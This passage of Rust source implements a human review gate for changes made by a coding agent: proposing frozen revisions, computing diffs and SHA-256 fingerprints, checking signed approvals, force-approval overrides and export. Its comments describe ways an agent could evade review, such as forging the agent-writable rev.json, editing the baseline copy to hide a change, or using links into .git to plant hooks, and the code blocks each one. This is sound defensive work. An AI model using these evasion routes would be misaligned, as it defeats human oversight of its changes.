                    fs::create_dir_all(parent)?;
                }
                fs::write(&to, bytes)?;
                #[cfg(unix)]
                if live.manifest[&path].exec {
                    use std::os::unix::fs::PermissionsExt;
                    fs::set_permissions(&to, fs::Permissions::from_mode(0o755))?;
                }
            } else if live.manifest.contains_key(&path) {
                copy_rel(session.root_base().through(&held), &tree, &path)?;
            }
        }
        drop(held);
        check_root(session.root_base())?;
        let since_ms = session
            .revs
            .get(&latest)
            .map(|r| r.at_ms)
            .unwrap_or(session.state.baseline_at_ms);
        let mut evidence_ops = collect_evidence_ops(recent_events, since_ms);
        // Merge any explicitly cited `evidence_op_ids` not already in the recent window.
        let mut cited_op_ids: Vec<String> = evidence_ops.iter().map(|c| c.op_id.clone()).collect();
        for op_id in &args.evidence_op_ids {
            let id = op_id.trim();
            if !id.is_empty() && !cited_op_ids.iter().any(|x| x == id) {
                cited_op_ids.push(id.to_string());
            }
        }
        let persisted_mem_ops = ledger
            .map(|l| l.cite_for_revision(&cited_op_ids, n))
            .unwrap_or_default();
        for op in &persisted_mem_ops {
            if !evidence_ops.iter().any(|c| c.op_id == op.op_id) {
                evidence_ops.push(OpChip {
                    op_id: op.op_id.clone(),
                    tool: op.tool.clone(),
                    summary: format!("{} {} ({} B)", op.tool, op.addr_hex, op.len),
                });
            }
        }
        let mut rec = RevisionRecord {
            rev: n,
            tree_hash: live.tree_hash.clone(),
            at_ms: now_ms(),
            manifest: live.manifest.clone(),
            summary: String::new(),
            rationale: String::new(),
            confidence: None,
            confidence_note: None,
            evidence_node_ids: Vec::new(),
            evidence_ops,
            memory_ops: persisted_mem_ops,
            resolution: None,
            binaries: Vec::new(),
            tree_sha256: None,
            links: Some(live_link_changes(session)),
            ir_version: ir.version,
            ir_nodes: ir_node_map(ir),
            stats: DiffStats::default(),
            origin: None,
        };
        apply_propose_args(&mut rec, args);
        rec.binaries = evidence_binaries(
            ir,
            &session.state.project_id,
            &rec.tree_hash,
            &rec.evidence_node_ids,
            session.state.baseline_at_ms,
        );
        // The stats, DIFF.patch and the fingerprint the person will sign are all read
        // back from the frozen tree itself, never from the root again.
        session.revs.insert(n, rec.clone());
        session.staged = Some((n, format!("revs/{stage_name}/tree")));
        let staged = write_staged_revision(session, &stage, &review_root, rec);
        session.staged = None;
        session.revs.remove(&n);
        let rec = staged?;
        if let Some(want) = expect_sha256 {
            if rec.tree_sha256.as_deref() != Some(want) {
                // `stage_guard` removes the stage: no revision is left behind.
                return Err(drifted());
            }
        }
        let stats = rec.stats;
        let dir = rev_dir(&session.dir, n);
        if dir.exists() {
            // Left by a build that froze in place; never a revision (it is past `latest_rev`).
            fs::remove_dir_all(&dir)?;
        }
        fs::rename(&stage, &dir)?;
        stage_guard.disarm();
        let mut dir_guard = RemoveOnDrop(Some(dir.clone()));
        let mut state = session.state.clone();
        state.latest_rev = n;
        state.status = ProjectionStatus::Proposed;
        state.history.push(RevisionBrief {
            rev: n,
            status: ProjectionStatus::Proposed,
            summary: rec.summary.clone(),
            at_ms: rec.at_ms,
            additions: stats.additions,
            deletions: stats.deletions,
            note: None,
            tree_sha256: rec.tree_sha256.clone(),
            signed: None,
        });
        write_json(&session.dir.join("state.json"), &state)?;
        dir_guard.disarm();
        session.state = state;
        let out = propose_summary(session, &rec, false);
        session.revs.insert(n, rec);
        Ok(out)
    }

    /// `GET /api/review`.
    pub fn view(
        &mut self,
        ir: &IrGraph,
        snapshots: Vec<SnapshotMeta>,
        q: ViewQuery,
    ) -> ReviewResult<ProjectionView> {
        self.view_if_changed(ir, || snapshots, q, None)
            .map(|v| v.expect("unconditional view always returns Some"))
    }

    /// `GET /api/review` with optional `etag` / `If-None-Match` short-circuit.
    /// Returns `Ok(None)` before computing file diffs or listing snapshots when the etag matches.
    pub fn view_if_changed(
        &mut self,
        ir: &IrGraph,
        snapshots: impl FnOnce() -> Vec<SnapshotMeta>,
        q: ViewQuery,
        if_none_match: Option<&str>,
    ) -> ReviewResult<Option<ProjectionView>> {
        // One git budget for the whole view (#782).
        let _git_budget = crate::git_base::view_budget();
        if self.session.is_none() {
            let tag = etag(0, ProjectionStatus::Idle, "");
            if if_none_match == Some(tag.as_str()) {
                return Ok(None);
            }
            return Ok(Some(empty_view(ir, snapshots(), q.scope)));
        }
        self.refresh_live(false)?;
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_ref().expect("session");
        let latest = session.state.latest_rev;
        let status_now = session.state.status;

        let target = match q.rev {
            Some(n) if session.revs.contains_key(&n) => TreeRef::Rev(n),
            Some(n) => {
                return Err(ReviewError::not_found(
                    "no_revision",
                    format!("revision {n} not found"),
                ))
            }
            None if latest == 0 || status_now.is_live() => TreeRef::Live,
            None => TreeRef::Rev(latest),
        };
        let base = match (q.scope, target) {
            (DiffScope::Cumulative, _) => TreeRef::Baseline,
            (DiffScope::Delta, TreeRef::Rev(n)) if n > 1 => TreeRef::Rev(n - 1),
            (DiffScope::Delta, TreeRef::Live) if latest > 0 => TreeRef::Rev(latest),
            (DiffScope::Delta, _) => TreeRef::Baseline,
            (DiffScope::SinceRev, _) => {
                let k = q.base.ok_or_else(|| {
                    ReviewError::bad_request("scope=since_rev requires base=<rev>")
                })?;
                if !session.revs.contains_key(&k) {
                    return Err(ReviewError::not_found(
                        "no_revision",
                        format!("base revision {k} not found"),
                    ));
                }
                TreeRef::Rev(k)
            }
        };

        let (revision, tree_hash, record) = match target {
            TreeRef::Rev(n) => {
                let rec = &session.revs[&n];
                (n, rec.tree_hash.clone(), Some(rec))
            }
            _ => (latest, live.tree_hash.clone(), None),
        };
        let status = match target {
            TreeRef::Rev(n) if n == latest && !status_now.is_live() => status_now,
            TreeRef::Rev(n) => history_status(&session.state.history, n),
            _ => status_now,
        };
        // One read of every byte this response shows and fingerprints (#782): the diff
        // and the fingerprint are built from the same copy, and the etag covers it, so a
        // swapped frozen file is a new response, never a 304 over the old diff.
        let target_manifest = manifest_of(session, target, &live.manifest);
        let base_manifest = manifest_of(session, base, &live.manifest);
        let mut shown_paths: BTreeSet<String> = changed_paths(&session.baseline, target_manifest)
            .into_iter()
            .collect();
        shown_paths.extend(changed_paths(base_manifest, target_manifest));
        let target_bytes = read_tree_bytes(session, target, target_manifest, &shown_paths);
        let links = link_changes(session, target);
        let computed = fingerprint_of(session, target_manifest, &target_bytes, &links);
        let tree_tampered = record
            .and_then(|r| r.tree_sha256.as_ref())
            .is_some_and(|recorded| Some(recorded) != computed.as_ref());
        let git_unavailable = matches!(target, TreeRef::Live) && live.git_unavailable;
        let tree_sha256 = computed
            .filter(|_| !tree_tampered && !git_unavailable)
            .unwrap_or_default();
        let recorded = match record {
            Some(r) => r.binaries.clone(),
            None => evidence_binaries(
                ir,
                &session.state.project_id,
                &tree_hash,
                &[],
                session.state.baseline_at_ms,
            ),
        };
        let binaries = binary_refs(ir, recorded);
        let binary_changed = binaries.iter().any(|b| b.changed);
        let mut current_etag = view_etag(revision, status, &tree_hash, &tree_sha256, tree_tampered);
        if binary_changed {
            // A rebuild changes what the view says about its evidence.
            current_etag.push_str(":binary-changed");
            for b in binaries.iter().filter(|b| b.changed) {
                if let Some(c) = &b.current {
                    current_etag.push(':');
                    current_etag.push_str(&c.short());
                }
            }
        }
        if !live.skipped.is_empty() {
            // What the view says about skipped paths can change with the tree hash
            // unchanged (an untracked file under `build/` appears) (#987).
            current_etag.push_str(&format!(
                ":skipped-{}-{}",
                live.skipped.count,
                diff_engine::fnv_hex12(live.skipped.sample.join("\n").as_bytes())
            ));
        }
        if if_none_match == Some(current_etag.as_str()) {
            return Ok(None);
        }

        // The old side of the whole change set is the base commit's tree, read from git
        // and verified, never the agent-writable baseline copy: the diff is exactly
        // "base commit -> signed tree", which is what Export's patch applies (#782). Without a
        // base commit nothing can be exported; if it cannot be read and verified, the
        // view offers nothing to sign.
        let git_old = match (base, session.state.git_head.as_deref()) {
            (TreeRef::Baseline, Some(head)) => {
                let link_paths: Vec<String> = exported_links(session, target_manifest, &links)
                    .map(|l| l.rel.clone())
                    .collect();
                crate::git_base::read_base_files(
                    &session.state.root,
                    head,
                    shown_paths.iter().chain(link_paths.iter()),
                )
                .ok_or(())
            }
            // A continued review's old side is the verified baseline copy and its links,
            // as Discard and Export read it (#1035 round 10: a type change got other ids
            // here than in Discard).
            (TreeRef::Baseline, None) if session.state.repinned_from.is_some() => {
                let link_paths: Vec<String> = exported_links(session, target_manifest, &links)
                    .map(|l| l.rel.clone())
                    .collect();
                let paths: Vec<String> = shown_paths.iter().chain(&link_paths).cloned().collect();
                repinned_base_files(session, &paths)
                    .map(|files| crate::git_base::BaseRead {
                        subject: String::new(),
                        files,
                    })
                    .map_err(|_| ())
            }
            _ => Err(()),
        };
        // Without a base commit the old side is the baseline copy in the review store; if
        // that is gone or replaced, the diff would be against nothing (#825).
        let base_unverified = matches!(base, TreeRef::Baseline)
            && if session.state.git_head.is_some() {
                // The paths shown are read one by one; the whole tree (its links, its
                // submodules, its ignore rules) is read too, so a base nothing can be
                // proposed against is never shown as verified (#1015 round 7).
                git_old.is_err() || session.rules().is_none()
            } else {
                !baseline_copy_present(session)
            };
        // Without a base commit every shown path's baseline copy is checked against its
        // entry, whatever the scope (#1015 round 9: a copy changed to match an edit hid
        // it); one that does not verify is read as missing, never shown.
        let base_unverified = base_unverified
            || (session.state.git_head.is_none()
                && baseline_copy_unverified(session, &shown_paths).is_some());
        let base_commit = session.state.git_head.as_ref().map(|sha| BaseCommit {
            sha: sha.clone(),
            subject: git_old
                .as_ref()
                .map(|read| read.subject.clone())
                .unwrap_or_default(),
            head_not_adopted: session.rebase_refused.as_ref().map(|(head, reason)| {
                HeadNotAdopted {
                    head: head.clone(),
                    reason: reason.to_string(),
                }
            }),
            // The very test `repin_base` refuses `base_readable` on, so it is offered
            // exactly when it would be taken (a639 round 7: the commit object alone gone,
            // with the rules still read, propose works and re-pin is refused).
            repin_head: (session.rules().is_none()
                && crate::git_base::is_git_dir(&session.state.root)
                && git_dir_id(&session.state.root) == session.state.git_dir_id)
                .then(|| read_git_head(&session.state.root))
                .flatten(),
            continued: false,
        });
        // A re-pinned review (#1015 round 9) names the commit it continued from: the
        // change set is fingerprinted and exported on it, its old side the verified
        // baseline copy (its last reviewed content), as the commit itself cannot be read.
        let base_commit = base_commit.or_else(|| {
            session.state.repinned_from.as_ref().map(|sha| BaseCommit {
                sha: sha.clone(),
                subject: String::new(),
                head_not_adopted: None,
                repin_head: None,
                continued: true,
            })
        });
        let git_old = git_old.ok().map(|read| read.files);
        let tree_sha256 = if base_unverified {
            String::new()
        } else {
            tree_sha256
        };
        let files = change_files(
            session,
            Some(&live.manifest),
            base,
            target,
            target_manifest,
            Some(&target_bytes),
            git_old.as_ref(),
            &links,
        );
        let stats = DiffStats::of(&files);
        let latest_rec = session.revs.get(&latest);
        let working_tree_dirty = latest_rec.is_some_and(|r| r.tree_hash != live.tree_hash);
        let changed_since_proposed = latest_rec
            .map(|_| rev_changed_paths(session, latest, &live.manifest))
            .unwrap_or_default();

        let project_id = session.state.project_id.as_str();
        let tests = test_items(ir, Some(project_id), &tree_hash);
        let live_proof = has_live_proof(ir, session.state.baseline_at_ms);
        let provenance = build_provenance(record, &files, &tests, live_proof, revision, ir);
        let target_ir = record
            .map(|r| r.ir_nodes.clone())
            .unwrap_or_else(|| ir_node_map(ir));
        let base_ir = match base {
            TreeRef::Rev(k) => &session.revs[&k].ir_nodes,
            _ => &session.state.baseline_ir,
        };
        let updated_at_unix_ms = record.map(|r| r.at_ms).unwrap_or(live.changed_at_ms);
        let frozen = matches!(target, TreeRef::Rev(_));
        let mut history = session.state.history.clone();
        for h in &mut history {
            // Derived here, never read back from `state.json` (#782).
            h.signed = None;
            if h.status == ProjectionStatus::Approved {
                h.signed = Some(self.approval_signed(h.rev));
            }
            // Only a fingerprint this response computed from the bytes it shows is listed:
            // the shown revision's. A recorded one is never passed on unverified.
            h.tree_sha256 = (frozen && h.rev == revision && !tree_sha256.is_empty())
                .then(|| tree_sha256.clone());
        }
        Ok(Some(ProjectionView {
            project_id: session.state.project_id.clone(),
            revision,
            status,
            etag: current_etag,
            updated_at_unix_ms,
            // A stored revision reports the IR version it was projected at, not the live one.
            ir_version: record.map(|r| r.ir_version).unwrap_or(ir.version),
            tree_hash,
            tree_sha256,
            frozen,
            tree_tampered,
            base_unverified,
            git_unavailable,
            base_commit,
            skipped: live.skipped.clone(),
            submodules_too_large: live.submodules_too_large.clone(),
            working_tree_dirty,
            changed_since_proposed,
            scope: q.scope,
            base_rev: match base {
                TreeRef::Rev(k) => Some(k),
                _ => None,
            },
            stats,
            provenance,
            files,
            ir_diff_summary: ir_diff_summary(base_ir, &target_ir),
            tests,
            binaries,
            binary_changed,
            snapshots: snapshots(),
            constraints: constraint_items(ir, Some(project_id)),
            history,
        }))
    }

    /// `POST /api/review/approve`: only the latest proposed revision whose frozen tree still
    /// matches the working tree. Returns the host feedback payload.
    ///
    /// `approval` is the person's signed request (`human_sig::stored_approval`); its body
    /// must name this project and the fingerprint of the revision as it is now, and it is
    /// kept with the revision as the proof Export checks (#782). An approved revision with
    /// no valid stored approval (approved before approvals were signed) can be approved
    /// again with one.
    pub fn approve(
        &mut self,
        revision: u32,
        note: Option<&str>,
        approval: Option<&Value>,
    ) -> ReviewResult<Value> {
        self.require_session()?;
        self.refresh_live(true)?;
        let reapprove = approval.is_some() && !self.approval_signed(revision);
        let live = self.live.as_ref().expect("refreshed");
        let session = self.session.as_mut().expect("session");
        let latest = session.state.latest_rev;
        let stale = |changed: Vec<String>| {
            ReviewError::conflict(
                json!({ "reason": "stale", "current_rev": latest, "changed_files": changed }),
            )
        };
        let Some(rec) = session.revs.get(&latest) else {
            return Err(stale(Vec::new()));
        };
        if revision != latest {
            return Err(stale(rev_changed_paths(session, latest, &live.manifest)));
        }
        let current = history_status(&session.state.history, latest);
        if current != ProjectionStatus::Proposed
            && !(reapprove && current == ProjectionStatus::Approved)
        {
            return Err(not_proposed(latest, current));
        }
        if rec.tree_hash != live.tree_hash {
            return Err(stale(rev_changed_paths(session, latest, &live.manifest)));
        }
        if let Some(approval) = approval {
            check_signed_tree(session, approval, TreeRef::Rev(latest), &live.manifest)?;
        }
        // And by SHA-256 (#986): the FNV manifest alone can be matched by a twin. After the
        // signed check, so a frozen tree that changed is `tree_changed`, not `stale`.
        if let Some(frozen) = session
            .revs
            .get(&latest)
            .and_then(|r| r.tree_sha256.clone())
        {
            if change_set_hash(session, TreeRef::Live, &live.manifest).as_deref()
                != Some(frozen.as_str())
            {
                return Err(stale(Vec::new()));
            }
        }
        self.finish_approve(revision, note, false, &[], approval)
    }

    /// Human override of the project and approve gates.
    ///
    /// Accepts a latest Proposed revision whose live tree has moved (`stale`),
    /// and a live tree with no revision yet when evidence is empty or a Test
    /// failed. Still refuses `empty_diff`, `not_proposed`, `no_session`, and a
    /// revision that is not the latest.
    ///
    /// `approval` as for [`Self::approve`]. At revision 0 its fingerprint must be the
    /// working tree's: checked before the tree is frozen, and again on the frozen
    /// revision 1, which stays proposed if the two differ.
    pub fn force_approve(
        &mut self,
        ir: &IrGraph,
        revision: Option<u32>,
        note: Option<&str>,
        approval: Option<&Value>,
    ) -> ReviewResult<Value> {
        self.require_session()?;
        self.refresh_live(true)?;
        let live_hash = self.live.as_ref().expect("refreshed").tree_hash.clone();
        let latest = self.session.as_ref().expect("session").state.latest_rev;
        if latest == 0 {
            if revision.is_some_and(|asked| asked != 0) {
                return Err(ReviewError::conflict(json!({
                    "reason": "stale",
                    "current_rev": 0,
                    "changed_files": [],
                })));
            }
            if let Some(approval) = approval {
                let live = self.live.as_ref().expect("refreshed");
                let session = self.session.as_ref().expect("session");
                check_signed_tree(session, approval, TreeRef::Live, &live.manifest)?;
            }
            return self.force_approve_live(ir, note, approval);
        }
        let reapprove = approval.is_some() && !self.approval_signed(latest);
        let current = history_status(
            &self.session.as_ref().expect("session").state.history,
            latest,
        );
        if current != ProjectionStatus::Proposed
            && !(reapprove && current == ProjectionStatus::Approved)
        {
            return Err(not_proposed(latest, current));
        }
        if revision.is_some_and(|asked| asked != latest) {
            let session = self.session.as_ref().expect("session");
            let live = self.live.as_ref().expect("refreshed");
            return Err(ReviewError::conflict(json!({
                "reason": "stale",
                "current_rev": latest,
                "changed_files": rev_changed_paths(session, latest, &live.manifest),
            })));
        }
        let frozen = self
            .session
            .as_ref()
            .expect("session")
            .revs
            .get(&latest)
            .expect("latest rev")
            .tree_hash
            .clone();
        if let Some(approval) = approval {
            let live = self.live.as_ref().expect("refreshed");
            let session = self.session.as_ref().expect("session");
            check_signed_tree(session, approval, TreeRef::Rev(latest), &live.manifest)?;
        }
        // Whether the working tree is the frozen revision is decided by SHA-256 from the
        // bytes, as `approve` decides it (#1015 round 7): `rev.json` (its manifest, its
        // `tree_hash`, its `tree_sha256`) is a file the agent can write, so a forged
        // revision whose recorded hash matches the live tree records no override.
        // The revision's tree hash is recomputed from what it froze, its link changes
        // included (#1035): a revision that changes a link is not `stale` for that alone.
        let (frozen_sha, live_sha, stored_sha, manifest_hash, links_match) = {
            let live = self.live.as_ref().expect("refreshed");
            let session = self.session.as_ref().expect("session");
            let rec = session.revs.get(&latest).expect("latest rev");
            (
                change_set_hash(session, TreeRef::Rev(latest), &live.manifest),
                change_set_hash(session, TreeRef::Live, &live.manifest),
                rec.tree_sha256.clone(),
                rev_tree_hash(rec),
                link_set_digest(&link_changes(session, TreeRef::Rev(latest)))
                    == link_set_digest(&live_link_changes(session)),
            )
        };
        // The frozen bytes are not the fingerprint recorded when it was proposed.
        if frozen_sha.is_none() || (stored_sha.is_some() && stored_sha != frozen_sha) {
            return Err(ReviewError::conflict(json!({
                "reason": "tree_changed",
                "error": "the revision's frozen files are not the ones recorded when it was proposed; review it again",
                "tree_sha256": frozen_sha,
                "frozen_tree_sha256": stored_sha,
            })));
        }
        // Link changes are not overridden (#1035): frozen ones that are not the working
        // tree's are a revision no live tree ever had (a link forged into `rev.json`), or
        // a link moved since; Export would refuse it (`link_mismatch`) either way.
        if !links_match {
            return Err(ReviewError::conflict(json!({
                "reason": "link_mismatch",
                "error": "the revision's link changes are not the working tree's; propose again",
                "current_rev": latest,
            })));
        }
        let moved = frozen != live_hash
            || manifest_hash != live_hash
            || live_sha.is_none()
            || live_sha != frozen_sha;
        let overrides: &[&str] = if moved { &["stale"] } else { &[] };
        self.finish_approve(latest, note, true, overrides, approval)
    }

    /// Freeze the live tree and approve it, skipping evidence and failing-test checks.
    fn force_approve_live(
        &mut self,
        ir: &IrGraph,
        note: Option<&str>,
        approval: Option<&Value>,
    ) -> ReviewResult<Value> {
        let live_hash = self.live.as_ref().expect("refreshed").tree_hash.clone();
        let project_id = self
            .session
            .as_ref()
            .expect("session")
            .state
            .project_id
            .clone();
        let failing = current_failing_tests(ir, project_id.as_str(), &live_hash);
        let summary = note
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .unwrap_or("Force approved");
        let args = ProposeArgs {
            summary: Some(summary.to_string()),
            ..ProposeArgs::default()
        };
        let created = self.propose_inner(ir, &[], &args, None, true, None)?;
        let rev = created["revision"].as_u64().unwrap_or(0) as u32;
        if let Some(approval) = approval {
            // The tree may have moved between the check above and the freeze: the frozen
            // revision must be exactly what was shown, else it stays proposed for review.
            let live = self.live.as_ref().expect("refreshed");
            let session = self.session.as_ref().expect("session");
            check_signed_tree(session, approval, TreeRef::Rev(rev), &live.manifest)?;
        }
        let mut overrides = vec!["empty_evidence"];
        if !failing.is_empty() {
            overrides.push("failing_tests");
        }
        self.finish_approve(rev, note, true, &overrides, approval)
    }

    /// Whether revision `n` has a stored approval signed by the desktop app's key that
    /// names this project, `n` and the fingerprint recorded when `n` was frozen.
    fn approval_signed(&self, n: u32) -> bool {
        let Some(session) = self.session.as_ref() else {
            return false;
        };
        let Some(hash) = frozen_fingerprint(session, n) else {
            return false;
        };
        let stored = read_approval(&session.dir, n);
        self.human
            .verify_stored_approval(&stored, &session.state.project_id, n, &hash)
            .is_ok()
    }

    fn finish_approve(
        &mut self,
        revision: u32,
        note: Option<&str>,
        forced: bool,
        overrides: &[&str],
        approval: Option<&Value>,
    ) -> ReviewResult<Value> {
        let session = self.session.as_mut().expect("session");
        if let Some(approval) = approval {
            write_json(
                &rev_dir(&session.dir, revision).join(APPROVAL_FILE),
                approval,
            )?;
        }
        let note = clean_note(note);
        set_history(
            &mut session.state.history,
            revision,
            ProjectionStatus::Approved,
            note.clone(),
        );
        session.state.status = ProjectionStatus::Approved;
        write_json(&session.dir.join("state.json"), &session.state)?;
        let mut out = json!({
            "project_id": session.state.project_id,
            "decision": "approve",
            "revision": revision,
            "note": note,
            "hunk_ids": [],
            "constraint_id": null,
        });
        if forced {
            out["forced"] = json!(true);
            out["overrides"] = json!(overrides);
        }
        Ok(out)
    }

    /// Host-only snapshot of an approved revision for the VM file transport.
    /// Reads no GitHub token and returns none.
    pub fn export_files(
        &mut self,
        project_id: &str,
        revision: u32,
        worktree_hash: &str,
    ) -> ReviewResult<Value> {
        self.export_snapshot(project_id, revision, worktree_hash, false)
    }

    /// `export_files` plus the old side Export's patch needs (#978): `base_files`, each
    /// changed path's mode and bytes in the base commit (`absent` where it has none), read
    /// from git and verified as the view's diff is, never from the agent-writable baseline
    /// copy, and `base_subject`. Refuses `no_base_commit` when the project has no base
    /// commit and `base_unverified` when its files cannot be read and verified.
    pub fn export_files_with_base(
        &mut self,
        project_id: &str,
        revision: u32,
        worktree_hash: &str,
    ) -> ReviewResult<Value> {
        self.export_snapshot(project_id, revision, worktree_hash, true)
    }

    fn export_snapshot(
        &mut self,
        project_id: &str,
        revision: u32,
        worktree_hash: &str,
        with_base: bool,
    ) -> ReviewResult<Value> {
        self.require_session()?;
        self.refresh_live(true)?;
        let session = self.session.as_ref().expect("session");
        if session.state.project_id != project_id {
            return Err(ReviewError::not_found(
                "project",
                "revision is not in this project",
            ));
        }
        let Some(rec) = session.revs.get(&revision) else {
            return Err(ReviewError::not_found("revision", "revision not found"));
        };
        let status = history_status(&session.state.history, revision);
        if status != ProjectionStatus::Approved {
            return Err(ReviewError::conflict(json!({
                "reason": "not_approved",
                "status": status.as_str(),
                "revision": revision,
            })));
        }
        let frozen = rec.tree_hash.clone();
        let live_hash = self.live.as_ref().expect("refreshed").tree_hash.clone();
        if worktree_hash != frozen || live_hash != frozen {
            return Err(ReviewError::conflict(json!({
                "reason": "tree_mismatch",
                "revision": revision,
                "worktree_hash": frozen,
                "live_worktree_hash": live_hash,
            })));
        }
        let root = session.state.root.clone();
        let links = links_of(session);
        // A link that reaches git's own data: `.git`, a path inside it, or a directory
        // holding one (the project root, an ancestor, a nested repository), changed or
        // not, tracked or not, at the end of a chain of links too (#1035). Applied in a
        // checkout, a write through it edits `.git/config` (`core.hooksPath`) or a hook.
        let changes = link_changes(session, TreeRef::Rev(revision));
        let reaching_git = links
            .iter()
            .chain(changes.iter())
            .chain(safe_symlinks(&root).iter())
            .find_map(|l| {
                let target = l.target.as_deref()?;
                link_reaches_git(&root, &l.rel, target).then(|| l.rel.clone())
            });
        if let Some(path) = reaching_git {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_git",
                "error": "a link that reaches .git (or a directory holding it, such as the \
                          project root) is not exported",
                "path": path,
            })));
        }
        // A link git lists or the base commit has leaves the project, under any name,
        // or an untracked link the review does not show is there (#1011).
        let escaping = links
            .iter()
            .find(|l| l.target.is_some() && link_leaves(&root, &l.rel))
            .map(|l| l.rel.clone());
        if let Some(path) = escaping_symlink(&root).or(escaping) {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_escape",
                "path": path,
            })));
        }
        // An absolute target names this machine's path, even one inside the project
        // (#1011): it is not the project's link on any other checkout.
        if let Some(path) = links
            .iter()
            .find(|l| l.target.as_deref().is_some_and(|t| t.starts_with('/')))
            .map(|l| l.rel.clone())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_absolute",
                "error": "a link with an absolute target is not exported; make it relative",
                "path": path,
            })));
        }
        if let Some(path) = self.live.as_ref().and_then(|l| l.unreviewed_links.first()) {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_unreviewed",
                "error": "an untracked link that leaves the project or has a build-output \
                          name is not in the review; remove it, or add it to git",
                "path": path,
            })));
        }
        // What the revision changes in links, frozen with it (#1035); unchanged links are
        // not carried. An absolute target is refused there too.
        if let Some(path) = changes
            .iter()
            .find(|l| l.target.as_deref().is_some_and(|t| t.starts_with('/')))
            .map(|l| l.rel.clone())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_absolute",
                "error": "a link with an absolute target is not exported; make it relative",
                "path": path,
            })));
        }
        // A target that is not UTF-8 is not exported: its bytes would not survive as text.
        if let Some(path) = links
            .iter()
            .chain(changes.iter())
            .find(|l| {
                l.target
                    .as_deref()
                    .is_some_and(|t| t.starts_with(NON_UTF8_TARGET))
            })
            .map(|l| l.rel.clone())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_not_utf8",
                "error": "a link whose target is not UTF-8 is not exported",
                "path": path,
            })));
        }
        // No target has a NUL or a line break in it (the non-UTF-8 form, which starts with
        // a NUL, is refused above), and no path is changed twice (#1035).
        if let Some(path) = links
            .iter()
            .chain(changes.iter())
            .find(|l| {
                l.target
                    .as_deref()
                    .is_some_and(|t| t.contains(['\0', '\n', '\r']))
            })
            .map(|l| l.rel.clone())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_bad_target",
                "error": "a link whose target has a NUL or a line break is not exported",
                "path": path,
            })));
        }
        let mut seen = BTreeSet::new();
        if let Some(path) = changes
            .iter()
            .find(|l| !seen.insert(&l.rel))
            .map(|l| l.rel.clone())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "link_mismatch",
                "error": "the revision changes this link twice; nothing is exported",
                "path": path,
            })));
        }
        // The frozen changes are `rev.json`'s, which the agent can write: each passes the
        // live links' policy, read from its text, and the set must be exactly the live
        // tree's link changes, by SHA-256 (#1035). A link forged into `rev.json` (with its
        // fingerprint recomputed) is in no live tree, so it is refused here whatever
        // approved it.
        if let Some(path) = changes
            .iter()
            .find(|l| {
                l.target
                    .as_deref()
                    .is_some_and(|t| target_leaves(&l.rel, t))
            })
            .map(|l| l.rel.clone())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "symlink_escape",
                "path": path,
            })));
        }
        if link_set_digest(&changes) != link_set_digest(&live_link_changes(session)) {
            return Err(ReviewError::conflict(json!({
                "reason": "link_mismatch",
                "error": "the revision's link changes are not the working tree's; nothing is \
                          exported",
                "revision": revision,
            })));
        }
        if let Some(large) = self
            .live
            .as_ref()
            .and_then(|l| l.submodules_too_large.first())
        {
            let error = if large.scope == "all_submodules" {
                format!(
                    "submodule {} was not compared: with it the submodules would have {} \
                     entries, more than the {} Review compares in all, so its checkout \
                     cannot be shown to be the commit the base records",
                    large.path, large.entries, large.max_entries
                )
            } else {
                format!(
                    "submodule {} has {} entries, more than the {} Review compares, so its \
                     checkout cannot be shown to be the commit the base records",
                    large.path, large.entries, large.max_entries
                )
            };
            return Err(ReviewError::conflict(json!({
                "reason": "submodule_too_large",
                "error": error,
                "path": large.path,
                "entries": large.entries,
                "max_entries": large.max_entries,
                "scope": large.scope,
            })));
        }
        if let Some(path) = self
            .live
            .as_ref()
            .and_then(|l| l.unreviewed_submodules.first())
        {
            return Err(ReviewError::conflict(json!({
                "reason": "submodule_unreviewed",
                "error": "a submodule's checkout is not the commit the base records (edited, \
                          moved or added files, or a new submodule), and Review does not \
                          show submodule files; commit or revert the change in the \
                          submodule first",
                "path": path,
            })));
        }
        let base_sha = fingerprint_base(session).to_string();
        let baseline = session.baseline.clone();
        let manifest = rec.manifest.clone();
        let mut files = Vec::new();
        let mut deleted = Vec::new();
        let mut total: u64 = 0;
        let held = link_paths(session, &manifest, &changes);
        for path in changed_paths(&baseline, &manifest) {
            if held.contains(&path) {
                // A link replaced this base file: it is carried with the links (#1035).
                continue;
            }
            if !export_path_ok(&path) {
                return Err(ReviewError::bad_request(format!("rejected path {path}")));
            }
            if files.len() + deleted.len() >= MAX_EXPORT_FILES {
                return Err(export_too_large(files.len() + deleted.len(), total));
            }
            if manifest.contains_key(&path) {
                let bytes =
                    read_tree_file(session, TreeRef::Rev(revision), &path).ok_or_else(|| {
                        ReviewError::internal(format!("missing frozen bytes for {path}"))
                    })?;
                total = total.saturating_add(bytes.len() as u64);
                if total > MAX_EXPORT_BYTES {
                    return Err(export_too_large(files.len() + 1, total));
                }
                let mode = if manifest[&path].exec {
                    "100755"
                } else {
                    "100644"
                };
                files.push(json!({
                    "path": path,
                    "mode": mode,
                    "encoding": "base64",
                    "content_base64": base64_encode(&bytes),
                    "sha256": sha256_hex(&bytes),
                }));
            } else {
                deleted.push(path);
            }
        }
        for link in exported_links(session, &manifest, &changes).cloned() {
            if files.len() + deleted.len() >= MAX_EXPORT_FILES {
                return Err(export_too_large(files.len() + deleted.len(), total));
            }
            let Some(target) = link.target else {
                deleted.push(link.rel);
                continue;
            };
            let bytes = target.into_bytes();
            total = total.saturating_add(bytes.len() as u64);
            if total > MAX_EXPORT_BYTES {
                return Err(export_too_large(files.len() + 1, total));
            }
            files.push(json!({
                "path": link.rel,
                "mode": "120000",
                "encoding": "base64",
                "content_base64": base64_encode(&bytes),
                "sha256": sha256_hex(&bytes),
            }));
        }
        // petard-host checks this signature against the files above before it commits.
        let approval = read_approval(&session.dir, revision);
        let mut out = json!({
            "ok": true,
            "revision": revision,
            "base_sha": base_sha,
            "worktree_hash": frozen,
            "files": files,
            "deleted": deleted,
            "approval": approval,
        });
        if with_base && session.state.git_head.is_none() && !base_sha.is_empty() {
            // A re-pinned review (#1015 round 9): the old side is the last reviewed
